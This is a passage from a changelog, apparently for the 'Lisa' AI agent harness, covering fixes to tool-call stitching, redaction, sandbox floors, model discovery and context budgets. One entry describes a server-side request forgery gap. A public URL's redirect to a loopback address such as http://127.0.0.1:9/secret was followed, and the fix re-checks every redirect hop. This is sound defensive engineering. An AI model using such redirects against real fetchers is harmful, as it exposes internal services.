#### The fetch primitive's redirect hop no longer bypasses the SSRF guard

- **What:** the private-IP guard is re-applied to every redirect hop
  through an httpx request hook, not only to the entry URL. A public URL
  that answers `302 Location: http://127.0.0.1:9/secret` is now refused;
  previously httpx followed the redirect and the request reached the
  internal address, returning its body.
- **Why:** `validate_url` is documented as the single source of truth
  for SSRF rejection and the SDK boundary states that SSRF protections
  are non-bypassable, but the check ran once, before the request. A
  redirect is a second URL the guard never saw. The gap was
  reproducible end to end: a mocked public host returned `INTERNAL
  SECRET` from a loopback address.
- **Tests:** `sdk/tests/test_fetcher.py`
  (`test_redirect_to_private_host_is_blocked`,
  `test_redirect_to_public_host_is_allowed`).

#### `fetch_page` honors its advertised `max_chars`, and reports binary content as not extractable

- **What:** a per-call `max_chars` is applied to the extracted text, so
  a request for the advertised maximum of 20000 characters returns that
  many. The extraction ceiling was a 12000-character constant applied
  before the per-call value, so every request above 12000 was silently
  truncated.
- **What:** a response whose content type is not text/HTML/XML/JSON — a
  PDF, for instance — is reported as having no extractable text. Tag
  stripping a PDF yielded binary garbage presented to the model as
  prose.
- **Tests:** `sdk/packs/core/tests/test_fetch_page_tool.py`
  (`test_fetch_page_honors_per_call_max_chars`,
  `test_fetch_page_reports_non_text_content`).

#### The documentation gate no longer reports sibling-repository links, and a doc-only change no longer runs the test matrix

- **What:** the documentation gate skipped links that point outside the
  repository. The workspace holds sibling repositories next to this one,
  and the corpus links to them (`../lisa-cli` in `README.md` and
  `docs/GETTING_STARTED.md`). The gate reported those links as broken,
  because the target does not exist inside this repository.
- **Why:** the gate cannot say whether a link into a sibling repository
  resolves, and the CI checkout does not contain the sibling repositories
  at all, so the same corpus passed locally and failed in CI. A gate that
  reports a defect that is not a defect trains its readers to ignore it.
- **What:** the gate now resolves a link against the repository root and
  leaves it alone when the target falls outside that root. Links inside
  the repository are still checked, including their anchors.
- **What:** the corpus assertion moved out of the unit suite. It had
  lived in `packstest/tests/test_check_docs.py`, which is part of the
  test matrix, so a documentation-only change still ran the full
  six-job, three-platform suite. The corpus check is the gate's own job
  and runs in the documentation workflow, where it belongs.
- **What:** the CI path filter no longer skips a `README.md` that lives
  inside a package source tree. The filter ignored `**/README.md`, which
  also matched `sdk/src/sdk/router/README.md` and the recovery pack's
  README. Both sit under a registered content root, so a change to one
  is a runtime change and must run the full matrix. The filter now
  re-includes the package source trees explicitly, and the gate's corpus
  uses the same rule, so the two lists cannot drift.
- **What:** the gate's anchor slugs now match GitHub exactly, including
  for headings that contain non-ASCII text. The previous rule dropped
  CJK characters entirely, so a heading's slug did not match the anchor
  GitHub renders for it.
- **What:** the gate recognizes setext headings, reports a broken anchor
  into a file that has no headings at all, and leaves code blocks alone
  when checking trailing whitespace and tab indentation. A hard tab in a
  Go example and a two-space Markdown hard break are both legitimate.
- **Compatibility:** no public behavior changes. The documentation
  workflow and the release workflow are unchanged from the commit that
  introduced them.

#### Text writes are newline-terminated, and their receipts say so

- **What:** `lisa-storage.write_file` stores text content
  newline-terminated and reports `trailing_newline_added` in its receipt,
  so the caller knows when the stored bytes differ from the bytes it
  sent. `lisa-storage.append_file` reports `appended_bytes` alongside
  the resulting file size. The write also reports a clean error for
  content that cannot be encoded as UTF-8 instead of raising out of the
  tool.
- **Why:** the 2026-10-19 glued-prompt defect. A session plan was
  written without its final newline and `cat` painted the shell prompt
  onto the last line of the file. The newline was never in the model's
  emitted tool-call arguments — the provider's payload lacked it — and
  the storage backend faithfully stored what it received, so every layer
  between the provider and the disk is byte-faithful. Storage is the
  layer that owns file semantics, so it enforces the POSIX text-file
  rule and reports that it did, rather than leaving the defect to
  recur silently on the next write. The `append_file` receipt reported
  `ok` for an append that moved no bytes, so the receipt did not prove
  an effect had landed; `appended_bytes` is the field that does.
- **Not affected:** binary content. A path with a binary suffix
  (`.png`, `.db`, `.pdf`, …) is stored byte-for-byte, because those
  formats put significant data in their final bytes.
- **Byte-faithful on every platform:** `write_file` and
  `write_model_manifest` write in binary mode, so the stored bytes are
  exactly the bytes that were sent. In text mode Python rewrites every
  `\n` as `\r\n` on Windows: the same content stored 6 bytes on POSIX and
  7 on Windows, and the receipt's `bytes` reported a size the file did
  not have. A storage primitive that reports a byte count must store
  that many bytes.
- **Tests:** `sdk/src/sdk/storage/tests/test_backend.py`
  (`test_write_file_adds_missing_trailing_newline`,
  `test_write_file_keeps_existing_trailing_newline`,
  `test_write_file_keeps_exactly_one_trailing_newline`,
  `test_write_file_keeps_leading_newline`,
  `test_write_file_xy_control_keeps_its_bytes`,
  `test_write_file_empty_content_is_untouched`,
  `test_write_file_leaves_binary_suffix_content_exact`,
  `test_write_file_rejects_non_utf8_content`,
  `test_write_file_stores_exact_bytes_on_every_platform`,
  `test_write_file_does_not_translate_inner_newlines`,
  `test_write_model_manifest_stores_exact_bytes`,
  `test_append_file_reports_appended_bytes`,
  `test_append_file_empty_append_reports_no_bytes_appended`,
  `test_append_file_rejects_non_utf8_content`),
  `mcp_server/tests/test_storage_server.py`
  (`test_write_file_newline_terminates_text`,
  `test_write_file_leaves_binary_content_exact`,
  `test_append_file_reports_appended_bytes`).

#### The MCP environment export no longer outlives the compile

- **What:** `runtime.mcp_pool.compile_mcp_configs` and
  `compile_proxy_configs` export `FRAMEWORK_ROOT`, `LISA_TIMEZONE`,
  `LISA_THREAD_DIR`, `LISA_USER_SLUG` and the two
  `LISA_THREAD_REDACTION_*` variables only for as long as the manifest
  load and the config compile need them. The ambient process
  environment is byte-for-byte what it was before the call.
- **Why:** the export existed so the manifest's `${VAR}` references
  expand and the child process inherits the host's resolved values — not
  so the host process kept them. Leaving them behind made the host
  process permanently carry the values it resolved at startup, so any
  later `HostConfig.from_env()` in the same process resolved its thread
  dir, user slug, timezone and thread-redaction from the previous
  runtime's values instead of its own (Lisa-Harness/lisa#3). In the
  test suite that made results order-dependent: a test that built a
  runtime through `HostConfig.from_env` silently picked up the
  previous test's `tmp_path`. The same defect applied to a long-lived
  host that rebuilds a runtime.
- **Not changed:** the values the child receives. The manifest
  expansion and the compiled `MCPClientConfig.env` carry exactly the
  same values as before, and a variable the host resolved no value for
  (`LISA_THREAD_REDACTION_PATTERNS` when the host has no custom
  patterns) is still absent from the child rather than inherited from
  a stale parent shell.
- **In-process servers:** the in-process `lisa-thread` server resolved
  its redaction policy from the ambient environment at connect time,
  which is after the export window closes. It now takes the
  host-resolved policy through the compiled config, matching how it
  already received `LISA_THREAD_DIR`, `LISA_USER_SLUG` and
  `LISA_TIMEZONE`. Without that, dropping the ambient export would
  have silently disabled redaction for the in-process server.
- **Tests:** the runtime suite now has an autouse environment
  hermeticity guard that restores `os.environ` after every test and
  fails the test that leaked, mirroring the existing `kernel` and `sdk`
  settings guards. The in-tree workaround that defensively deleted the
  leaked variables in `runtime/tests/test_replay_budget_wiring.py` is
  gone.
- **Regression tests:**
  `runtime/tests/test_mcp_pool_env_propagation.py`
  (`test_compile_mcp_configs_leaves_os_environ_unchanged`,
  `test_compile_mcp_configs_restores_preexisting_env_values`),
  `mcp_server/src/mcp_server/thread/tests/test_thread_server.py`
  (`test_thread_read_range_redaction_uses_explicit_values_over_env`).

## [0.1.1] — 2026-10-20

### Fixed

#### Parallel tool calls that share a stream index are no longer merged into one

- **What:** the kernel's streamed tool-call stitcher identifies a call by
  its `id` and tracks its completion from its argument payload, so
  parallel calls that share an index stay separate, a call is never
  split by a repeated id, a late id, a repeated tool name or a name
  streamed in pieces, calls at distinct indices stay separate even
  without an id, and no call ever ends up holding two payloads glued
  together. The slots the stitcher allocates cannot collide with a
  backend's own indices. The OpenAI-compatible gateway repairs a tool
  call whose arguments do not parse into the empty object before
  replaying it, so a refused call cannot kill the turn that follows it.
  The Anthropic, Google and Bedrock gateways coerce the same payloads
  through one shared helper. The repair validates against strict JSON:
  it rejects the non-finite constants Python accepts, integers beyond
  the float64 range a strict backend decodes with, and lone surrogates
  the transport's UTF-8 encoder cannot write — while keeping legitimate
  large integers such as 64-bit ids.
- **Why:** the 2026-10-19 MiniMax M3.1 Flash turn failure. Ollama streams
  every parallel tool call with `index: 0` and distinguishes them only by
  `id`; stitching by `index` alone merged three calls into one named
  `lisa-storage.list_fileslisa-storage.read_filelisa-storage.read_file`
  with three JSON objects glued end to end. The turn loop correctly
  refused to dispatch the unparseable payload, but the broken call stayed
  in the message history. The next request replayed it and Ollama
  answered `400 invalid tool call arguments`, killing the turn. Backends
  that use distinct indices per call are unaffected.
- **Tests:** `kernel/tests/test_streaming.py`
  (`test_aggregate_separates_parallel_calls_sharing_an_index`,
  `test_aggregate_keeps_fragments_of_one_call_together`,
  `test_aggregate_keeps_indexed_calls_with_distinct_indices_apart`,
  `test_aggregate_keeps_a_call_whole_when_the_id_repeats`,
  `test_aggregate_synthetic_slot_does_not_collide_with_a_later_index`,
  `test_aggregate_separates_distinct_indices_without_ids`,
  `test_aggregate_keeps_one_call_whole_when_the_id_arrives_late`,
  `test_aggregate_separates_calls_at_a_shared_index_when_the_first_has_no_id`,
  `test_aggregate_keeps_one_call_whole_without_an_index`,
  `test_aggregate_a_negative_backend_index_keeps_its_own_call`,
  `test_aggregate_keeps_a_call_whole_when_the_name_repeats`,
  `test_aggregate_joins_a_tool_name_streamed_in_pieces`,
  `test_aggregate_gives_a_late_id_the_call_it_names`,
  `test_aggregate_never_glues_two_complete_payloads`,
  `test_aggregate_never_glues_across_indices`,
  `test_aggregate_never_glues_a_repeated_id_with_two_payloads`,
  `test_aggregate_keeps_a_late_id_at_its_own_index`,
  `test_aggregate_never_gives_two_calls_the_same_id`,
  `test_aggregate_never_glues_two_different_tool_names`);
  `sdk/tests/test_anthropic_gateway.py`
  (`test_normalize_repairs_unparseable_tool_call_arguments`,
  `test_normalize_repairs_length_cut_tool_call_arguments`,
  `test_normalize_repairs_empty_tool_call_arguments_string`,
  `test_normalize_keeps_parseable_tool_call_arguments_untouched`,
  `test_repair_rejects_python_lenient_json_constants`,
  `test_repair_keeps_a_finite_large_float`,
  `test_repair_rejects_a_non_object_json_payload`,
  `test_repair_rejects_a_dict_holding_a_non_finite_float`,
  `test_coerce_tool_arguments_object_rejects_invalid_payloads`,
  `test_coerce_tool_arguments_object_keeps_a_valid_dict`,
  `test_anthropic_tool_use_input_is_always_an_object`,
  `test_normalize_repairs_the_flat_tool_call_shape`,
  `test_responses_input_repairs_unparseable_tool_call_arguments`,
  `test_repair_rejects_an_integer_beyond_the_float64_range`,
  `test_repair_keeps_an_integer_within_the_float64_range`,
  `test_repair_keeps_a_large_64_bit_integer`,
  `test_repair_keeps_an_integer_below_the_float64_boundary`,
  `test_repair_degrades_a_too_deeply_nested_payload`,
  `test_repair_rejects_a_lone_surrogate`,
  `test_coerce_tool_arguments_object_rejects_an_oversized_integer`);
  `sdk/tests/test_google_gateway.py`
  (`test_gemini_tool_call_args_are_coerced_to_an_object`);
  `sdk/tests/test_bedrock_gateway.py`
  (`test_bedrock_tool_call_args_are_coerced_to_an_object`).

#### A recovered turn no longer reports a fabricated resource-budget exhaustion

- **What:** the sticky `capability_limit_hit` latch no longer discards a
  turn's final answer. A per-target call cap rejection mid-turn (the
  model exceeding `fetch_page`'s 8-per-turn cap, say) sets the latch and
  feeds the rejection back so the model can adapt; when the model then
  recovers — delegates research, lands its writes, finishes cleanly —
  the finished answer now stands. The fabricated "I've reached a resource
  budget for this turn" yield fires only when the turn genuinely ends
  with no content, preserving the b79ba861 contract that a capped-out
  loop is never mistaken for a natural empty completion.
- **Why:** the 2026-10-17 turns 873/874 incident: `fetch_page` hit its
  cap mid-turn, the model observed the rejection, delegated the remaining
  verification, rewrote all three `vhs-demo` files, and produced a complete
  final answer — which `_finalize_turn_result` erased (`content = ""`)
  and replaced with the resource-budget question. The operator saw a
  false exhaustion claim while the work was done; the fabricated claim
  persisted to the thread unredacted and re-fired on later turns.
- **Tests:** `kernel/tests/test_turn_runner.py`
  (`test_run_turn_execution_policy_caps_specific_capability_calls` now
  pins the recovered-final-answer contract;
  `test_capability_cap_with_no_final_content_surfaces_resource_budget_yield`
  pins the complementary empty-end yield).

#### The fabricated resource-budget claim is redacted from thread context

- **What:** `sdk/thread/redaction.py`'s `DEFAULT_REDACTION_PATTERNS` and
  the core pack's `content/redaction_patterns.yml` add
  `I've reached a resource budget[^\n]*` — the b79ba861 fallback
  question text — so read-time redaction strikes it from thread excerpts
  exactly like the older cap-fire phrasings ("I've hit my iteration
  budget", "iteration cap N reached", "turn budget exhausted").
- **Why:** the redaction set was authored against the *old* yield
  phrasings; b79ba861's new "resource budget" text matched none of the
  patterns, so the fabricated exhaustion claim persisted into model
  context and the model read its own false self-report back as ground
  truth (the re-fire loop the pattern set exists to break).
- **Tests:** `runtime/tests/test_thread.py`
  (`test_core_pack_redaction_patterns_match_defaults` pins YAML/framework
  parity), `runtime/tests/test_bootstrap.py` (pattern-count assertions
  now derive from `DEFAULT_REDACTION_PATTERNS` instead of a literal).

#### Routing intent detection quarantines host-authored piped-data blocks

- **What:** `_detect_query_intents` strips `<piped-input>` blocks from
  the scan surface before matching mode keywords/patterns; a query that
  is only the block detects no intents. An unclosed marker truncates the
  scan surface at the marker (everything after it is data).
- **Why:** the 2026-10-17 VHS incident: a pasted tape's own directive
  `Set Shell bash` matched shell mode's `bash` keyword inside the PASTED
  DATA, the routing hint demanded a `transition_stage` to shell, and
  when the model kept working on the tape the forced-action enforcer
  synthesized the handoff itself — yanking the coding turn into shell
  mode mid-task and (via the handoff's persisted owner mode) leaving
  later turns starting there too.
- **Tests:** `kernel/tests/test_turn_runner.py`
  (`test_detect_query_intents_strips_piped_input_blocks`,
  `test_detect_query_intents_piped_input_only_query_detects_nothing`,
  `test_detect_query_intents_unclosed_piped_input_block_truncates_scan`).

#### fetch_page's max_chars bounds are visible in the tool schema

- **What:** the `max_chars` parameter description now states the
  500–20000 acceptance range (and the slice-don't-exceed guidance), so
  the schema the model sees warns before the pydantic rejection fires.
- **Why:** the 2026-10-17 turns 873/874: the model issued `max_chars`
  40000/120000/80000 fetches — three of the tool's eight per-turn calls
  burned on schema rejections whose bound was invisible in the
  description, directly accelerating the cap that triggered the
  exhaustion incident above.
- **Tests:** `sdk/packs/core/tests/test_fetch_page_tool.py` (existing
  suite; the schema surfaces the new description verbatim).

### Added

#### Sandbox capability: pack-contributed floors with exclusive merge

- **What:** the sandbox is now a named kernel capability
  (`providers.capabilities.sandbox`) in the memory-capability shape: the
  kernel owns the concept and a declarative floor vocabulary, one pack owns
  the implementation (today `lisa-pack-bwrap`, declaring itself via the new
  `lisa.extensions.sandbox` entry point), and any pack may contribute floor
  needs via `lisa.extensions.sandbox_floors`. Contributions merge
  **exclusively** onto the harness-authored floor at session assembly
  (`kernel.sandbox_floor`): scalar axes named by two packs must carry
  identical values, `paths` union with per-path agreement, a contribution
  may only add to the authored floor (identical restatement is inert,
  contradiction is a load-time policy error naming both authors, the axis,
  and both values), and contributions require an authored floor to attach
  to (even an empty one). The merged floor is validated by the
  implementation's own parser before materialization, then written into the
  owner's binding configuration under `sandbox.floor` — so the
  implementation's `floor_from_config` and the kernel's
  `project_execution_floor` (what composing packs verify against) resolve
  one identical floor.
- **Why:** the floor was authored statically while pack needs are
  runtime-derived — the 2026-10-14 `coding_run_check` abort ("bwrap sandbox
  floor does not permit worktree writes") happened because the coding
  pack's worktree parent derives from the host `data_dir` at runtime, and
  the hand-copied floor paths drifted after a data-dir switch. The same
  holds for language-platform caches (uv's `~/.cache/uv`, Go's
  `~/.cache/go-build` + `~/go/pkg/mod`): the toolchain sets the location,
  so the first consumer (lisa-pack-coding) derives both the worktree
  parent and the configured toolchain's cache roots from its own config.
  Packs know their own sandbox needs; this gives them a trusted channel
  to declare them without widening what the model can forge. Platform
  consistency: with no implementation registered (a Windows host without
  bubblewrap), pack-vs-pack agreement is still validated but the floor
  is inert, and consumers fail closed exactly as before — the facility
  changes no enforcement.

### Fixed

#### Model discovery is retirement-aware and never pins a dead or dying model

- **What:** `/models discover` now drops retired and expired models before
  they can win a pin. The Ollama probe checks every tag against
  `/api/show` — a 410 Gone drops the tag (Ollama keeps retired cloud tags
  in `/api/tags` while every generation call fails). The OpenRouter probe
  honors the catalog's per-model `expiration_date` (expired rows are
  dropped; upcoming expiries are carried on the model and emitted as
  `expires_at` in the proposal) and excludes `:batch` Batch-API-only
  twins the interactive turn loop cannot drive. The default/mode-pin
  heuristics additionally skip any model that is expired, expiring
  within 30 days, or batch-only — dropped models never enter the
  proposal at all; soon-expiring ones stay listed (with `expires_at`
  visible) but cannot be pinned. Dropped ids are rendered as a note in
  the discovery output. The gpt-5 variant ranker now strips provider
  prefixes (`openai/gpt-5.4-mini` previously collapsed to the same rank
  as `openai/gpt-5.2-mini`, leaving discovery order to pick the cloud
  default), and the Anthropic 404 fallback tuple was refreshed from
  dated 2025 snapshot ids to stable aliases.
- **Why:** a from-scratch demo pinned `deepseek-v4-flash:cloud` as the
  default — retired on Ollama's remote host on 2026-09-25 while still
  listed by `/api/tags` (verified live: 410 Gone on both `/api/show` and
  `/api/chat`). No layer consulted retirement state, so the generated
  `models.proposed.yaml` was broken on its first turn.
- **Tests:** `runtime/src/runtime/model_discovery/tests/test_probes.py`
  (`test_retired_410_model_dropped_with_note`),
  `test_openrouter_probe.py` (`test_expired_rows_dropped_with_note`,
  `test_upcoming_expiry_carried_on_model`, `test_batch_variants_excluded`),
  `test_manifest.py` (`test_local_default_skips_expired_model`,
  `test_local_default_skips_soon_expiring_model`,
  `test_cloud_default_skips_batch_variant`,
  `test_cloud_default_prefers_cheaper_variant_with_prefix`).

### Changed

#### The runtime stamps the yield's context and resume mode on `HostCommandResult.data`

- **What:** a turn that ends in the `yield` terminal action now carries
  `data["yield_context"]` (the kernel-supplied reason — question origin,
  recovery-stall description, capability limit) and `data["yield_mode_id"]`
  (the mode a forced yield routes to) beside the existing `data["yielded"]`
  question and `data["remediation"]` command lines. Built by the new
  `_yield_payload` helper. Covered by
  `runtime/tests/test_host_command_result_yield.py`.
- **Why:** `TurnResult.yielded` already documented the intent that hosts
  "render the question with its context", but the context and target mode
  were dropped at the `HostCommandResult` seam — hosts could only show the
  bare question and had to parse prose for the why. This matches the existing
  structured-approval precedent (`data["approval"]`), where hosts render a
  panel from fields instead of parsing text.
- **Tests:** `runtime/tests/test_host_command_result_yield.py`
  (`test_handle_message_yield_payload_carries_context_and_mode`).

### Documentation

- Consolidated obsolete I/O, test/release-readiness, routing, budget, and
  residency reports into maintained guides; historical details remain in Git.
- Added a documentation index, framework-versus-CLI onboarding, configuration,
  host integration, storage, context lifecycle, memory, testing, and
  troubleshooting references.
- Updated package READMEs and authoring examples against current contracts;
  corrected selector/required-budget semantics and model-router rule ordering.
- Added private vulnerability reporting and an original Code of Conduct.
  Private reporting setup and a confidential conduct contact remain release
  requirements.

### Fixed

#### A reasoning model that burns its completion budget on a clean stop no longer strands the turn

- **What:** the turn loop's completion rescues now cover the burnout
  shape: a `finish_reason='stop'` completion with empty visible content,
  no tool calls, substantial `reasoning_content`, and completion tokens at
  ≥90% of the per-call budget is retried once at the doubled budget
  (context-window capped) on all three paths — streamed, non-streaming,
  and the tool-calls-fallback regeneration. `StreamedCompletionAdapter`
  also surfaces the aggregate's `finish_reason` now, so streamed-path
  diagnostics no longer read `finish_reason=unknown`.
- **Why:** the 2026-10-13 turn 789 stall (glm-5.3-flash:cloud,
  coding_execute): the model re-deliberated a `coding_edit_files` payload
  across its whole budget — a `length` truncation, the doubled 32k rescue,
  then a clean-stop 32k reasoning burn — and the turn ended handing back a
  121KB reasoning-tail caveat with nothing dispatched. The rescues only
  matched `finish_reason='length'`; a reasoning loop running out of budget
  does not always surface `length` on every backend.
- **Tests:** `kernel/tests/test_streaming.py`
  (`test_turn_runner_rescues_reasoning_burnout_completion`,
  `test_turn_runner_rescues_reasoning_burnout_stream`,
  `test_turn_runner_reasoning_burnout_below_burn_share_not_retried`,
  `test_turn_runner_reasoning_burnout_respects_context_cap`,
  `test_streamed_completion_adapter_surfaces_finish_reason`,
  `test_streamed_completion_adapter_truncated_surfaces_aggregate`).

### Changed

#### Streamed tool calls dispatch in one pass — no non-streaming regeneration

- **What:** `StreamedChunk` carries `tool_call_deltas`; the OpenAI-compatible
  gateway parses `delta.tool_calls` fragments (with the sanitize/restore pair
  now applied on the stream path), `_aggregate_streamed_chunks` stitches them
  by `index` into the OpenAI tool-call shape, and `_streamed_gateway_completion`
  dispatches a `finish_reason='tool_calls'` stream directly when deltas were
  parsed instead of regenerating the whole content non-streaming. Backends that
  signal `tool_calls` with no deltas keep the regeneration path unchanged.
- **Why:** The discarded stream pass was a measured 1.21x tax on every
  tool-call iteration and ~24% of provider wall time (121 hidden passes vs 172
  recorded calls in the 2026-10-12 afternoon window).
- **Tests:** `kernel/tests/test_streaming.py`
  (`test_aggregate_stitches_tool_call_deltas_by_index`,
  `test_turn_runner_stream_tool_deltas_skip_the_fallback_complete`),
  `sdk/tests/test_gateway_streaming.py`
  (`test_openai_gateway_stream_parses_tool_call_deltas`,
  `test_openai_gateway_stream_restores_dotted_tool_names`,
  `test_openai_gateway_stream_text_only_yields_no_deltas`).

### Fixed

#### A resumed turn that re-hit the stuck-stage cap crashed with UnboundLocalError

- **What:** `_run_turn_inner` (kernel turn runner) now seeds
  `effective_model_def` from the pre-gate model resolution before the
  tool loop; each loop pass overwrites it.
- **Why:** A lifecycle action can break the loop on its first pass — a
  resumed continuation enters with its restored stall counter one below
  the stuck-in-stage cap (the pause path decremented before
  snapshotting) and the first pass's own increments reach it, so the cap
  pauses before any iteration body assigns the model and
  `_finalize_turn_result` read the never-assigned `effective_model_def`,
  raising `UnboundLocalError` on every resume attempt (2026-10-12
  18:00/18:12 UTC: the paused "SP-5" turn failed to finalize each time).
- **Tests:** `kernel/tests/test_turn_continuation.py`
  `::test_stuck_cap_pause_persists_a_resumable_continuation`.

### Removed

#### Dead context plumbing — unconsumed seams, always-zero budget fields, and the duplicate broker path

- **What:** Removed the eight pieces of dead or misleading context
  plumbing identified in the 2026-10-12 context-system review:
  (1) `kernel/context/context_keys.py`
  (zero importers); (2) the never-invoked `DataSanitizer` seam —
  `seams.protocols.DataSanitizer`, `context/data_sanitizer.py`
  (`PassThroughSanitizer`), `ContextSeams.data_sanitizer`, and the
  vulture allowlist entry masking it (real redaction is the runtime's
  thread `ThreadRedactionPolicy`); (3) the write-only module-global
  extension-item builder (`set_extension_item_builder` /
  `reset_extension_item_builder`) and its sole wrapper
  `sdk.context.context_broker` +
  `sdk.context.extension_item_builder.set_production_extension_item_builder`
  (the turn loop receives the builder explicitly via
  `ContextSeams.extension_item_builder`); (4) the always-zero
  `stable_prefix_tokens` / `conversation_tokens` / `tool_schema_tokens`
  fields on `ContextMapperRequest` / `ContextBudgetSnapshot` (every
  caller passed 0, so the mapper's "model-aware budget" never subtracted
  them — the real enforcement point is `fit_request_context`);
  (5) the dead retrieval-lane budget knob
  `context_budget_retrieval_max_tokens` /
  `LISA_CONTEXT_BUDGET_RETRIEVAL_MAX_TOKENS` (the lane's only section is
  bypassed by the allocator by design); (6) the
  `publish_context_usage_event` stub (unwired event bus, stdlib log only)
  and with it the duplicated `drop_reason` key in
  `ContextBudgetAllocator.summary()`; (7) the single-caller
  `build_brokered_context_markdown` wrapper (callers use
  `build_session_mapped_context_markdown` directly); (8) the
  `lisa-context` MCP server (`mcp_server/context/`, its entry point,
  registry + launch-manifest entries, and tests) whose `broker_context`
  tool duplicated the in-process mapper path and was called by nothing in
  the repo — plus two renames of modules reduced to stale names:
  `kernel/context/context_broker.py` → `ambient.py` (ambient facts only)
  and `kernel/context/context_frames.py` → `content_registry.py` (now
  exposing a public `get_content_registry()` instead of the private
  `_content_registry` import), and the test-only
  `DiscoveryReport.notes` / `DiscoveryReport.results_for` accessors.
- **Why:** Dead seams and budget knobs that look enforced but are not
  make the context budget story read as stronger than it is, and unused
  config accrues readers.
- **Tests:** behavior-preserving deletions; the receipt is the full
  verification loop green (`runtime/tests/test_context_assembly.py`,
  `runtime/tests/test_context_selection.py`,
  `mcp_server/tests/test_cli_contract.py`,
  `mcp_server/tests/test_in_process_registry.py`,
  `mcp_server/tests/test_mcp_servers.py`,
  `runtime/src/runtime/model_discovery/tests/test_discover.py` updated or
  trimmed to stop referencing removed symbols).

### Added

#### Context residency by allocation — bounded replay working set, stub coherence, standing state ledger

- **What:** The three-rule residency design shipped with the original RFC
  consolidated into [context lifecycle](docs/CONTEXT_LIFECYCLE.md):
  (R2) the turn-start replay working set is
  recomputed under a byte budget — `build_open_task_messages` /
  `project_tool_messages` accept `budget_bytes`; three tighten-only layers
  set it: host ceiling `HostConfig.context_budget_replay_max_bytes`
  (65536, env `LISA_CONTEXT_BUDGET_REPLAY_MAX_BYTES`), session knob
  `context.history.replay_max_bytes`, core default 32768 (16KB noted as
  adequate most of the time). Over-budget replayed results collapse to
  recoverable ref-stubs; newest stay verbatim. (R1) stub recognition and
  page-pointer coherence fixes below. (R3) a standing state ledger rides the
  `## Turn Lifecycle` block every iteration: `_TurnState.active_refs`
  captures every `r<sha256>`/`t<turn>.m<idx>` ref tool outputs carry, and
  deterministic writes-landed/attempted + refs-held lines render from
  effect receipts — zero model tokens, O(work-done).
- **Why:** The thread store is lossless but context residency was not
  bounded: the replay path — the one context path the 8k lane budget never
  saw — replayed the open task's tool results verbatim, growing linearly
  (six 6KB results = 36KB). The 97%-prompt token split
  (`docs/TOKEN_BUDGET.md`) is the cost this exists to move.
- **Tests:** `runtime/tests/test_thread_replay.py`
  (bounded/unbounded working set; inventory refs expand to original bytes);
  `runtime/tests/test_replay_budget_wiring.py` (knob tightens, core default
  bounds, absent knob verbatim, knob cannot exceed env ceiling);
  `kernel/tests/test_session_plan.py::test_compile_session_plan_accepts_replay_max_bytes`;
  `kernel/tests/test_effect_receipts.py::
  test_dispatch_captures_active_refs_from_stub_envelopes`;
  `kernel/tests/test_control_channel.py::test_budget_briefing_carries_state_ledger_lines`,
  `test_budget_briefing_ledger_lines_omitted_when_empty`.

### Fixed

#### The turn's capability block kept describing the entry mode after a mid-turn handoff

- **What:** The mid-turn handoff path in
  `kernel/src/kernel/turn_runner/__init__.py`,
  `_execute_mid_turn_handoff`, now reassembles the turn's own user
  message (replaced in place at `state.transcript_start`; no new
  synthesized user messages) with the recompiled post-handoff capability
  manifest via the new `_recompile_manifest_and_refresh_user` /
  `_refresh_user_message_capability_block` helpers, threading
  `assemble_user` through the `_intercept_transition_stage` →
  `_intercept_mode_handoff` → `_dispatch_turn_tool_calls` →
  `_execute_prepared_tool_call` chain.
- **Why:** The capability block was assembled once at turn start against
  the entry mode's tool surface and never refreshed, even though the
  handoff rebuilds the tool surface and recompiles the manifest. The
  stale block — rendered `<authoritative>` by the host — stayed the
  newest user state: on the 2026-10-10 p920 turn 664, the executor handed
  off to `coding_execute` (36 coding tools advertised), read its own
  "mode: default / available_tools: 16" block, concluded the coding tools
  were unavailable, and reported the contradiction as a harness defect
  instead of implementing; the write-contract backstop then burned two
  more completions. The same staleness was present (and merely survived)
  on successful prior executor turns, e.g. 662.
- **Tests:** `kernel/tests/test_handoff_user_context_refresh.py`
  (post-handoff the newest user message names the active mode and the
  entry-mode block does not survive as newest; the refresh replaces in
  place — one capability block, one query line).

#### Approval-required tools were validated only after the approval pause

- **What:** `execute_tool` now calls an optional, effect-free module
  `preflight(ctx)` after parameter validation and before requesting
  approval. An error `ToolResult` from it is returned to the model as a
  normal in-turn tool error and no approval is requested; `None` proceeds
  to the approval pause. Receipt-bearing calls skip preflight because
  `execute` re-validates.
- **Why:** Approval ends the turn. A `coding_edit_files` batch (2026-10-09,
  turn 623) carried two `main.go` `old_text`s written from memory with
  three tabs instead of two; the mismatch surfaced only after the
  auto-approved `/approve`, in a recovery turn whose replayed working set
  no longer held the reads needed to correct it, so the model re-read
  everything and never landed the edit.
- **Tests:** `kernel/tests/test_approval.py::
  test_failed_preflight_returns_error_before_requesting_approval`,
  `test_passing_preflight_requests_approval_and_receipt_skips_it`.

#### Tool-result residency was a fixed 64KB with an 8KB per-result cap

- **What:** The provider-only projection kept at most 64KB of tool output
  per model call, and any single work result over 8KB (recall pages over
  32KB) was previewed even with the budget mostly free. Neither number
  looked at the model. The kernel now sizes the budget from the effective
  model's manifest `context_window` through one resolver,
  `kernel.context.context_budget.tool_context_budget_bytes`
  (`tool_context_window_share` 0.25 × window × 4 chars/token), and passes
  it to `ContextHooks.project_messages(..., budget_bytes=...)` on every
  model call. A model without a declared window falls back to
  `context_default_window_tokens` (131072 → 128KB), which the context
  mapper now shares instead of its own literal. The per-result caps are
  removed: a result stays verbatim whenever it fits the bytes newer results
  left. The turn-start replay ceiling and `replay_max_bytes` still bound
  what carries across turns.
- **Why:** A `coding_execute` turn (2026-10-09, turn 622) re-read seven
  12–15KB source files 3–4 times each and hit the 20-iteration cap with
  zero edits: every file was previewed on arrival by the 8KB cap, and the
  ~120KB working set thrashed through the 64KB budget.
- **Tests:** `kernel/tests/test_tool_context_budget.py`;
  `kernel/tests/test_turn_runner_prompt_segments.py::
  test_projection_budget_is_sized_from_the_model_context_window`;
  `sdk/tests/test_thread_search.py::TestProjectionBudgetOnlyResidency`.

#### Tool-result projection starved the model past the turn budget

- **What:** `project_tool_messages` decided residency from a turn-wide
  "pressure" flag computed over all raw tool bytes the turn ever produced,
  not what stayed resident. Once a turn passed 64KB of raw results the flag
  stuck: eviction left ~12KB resident, yet every new result became a
  ~400-char preview (a 600-char read became a *larger* preview), and every
  `thread_read_content` expansion was pointered back to its own ref, so
  expanding was a no-op. Projection now allocates newest-first against the
  resident budget: a result stays verbatim when it fits its per-result cap
  (8KB work, 32KB recall pages) and the bytes left after newer results;
  only results that do not fit are abbreviated (stored pages pointer,
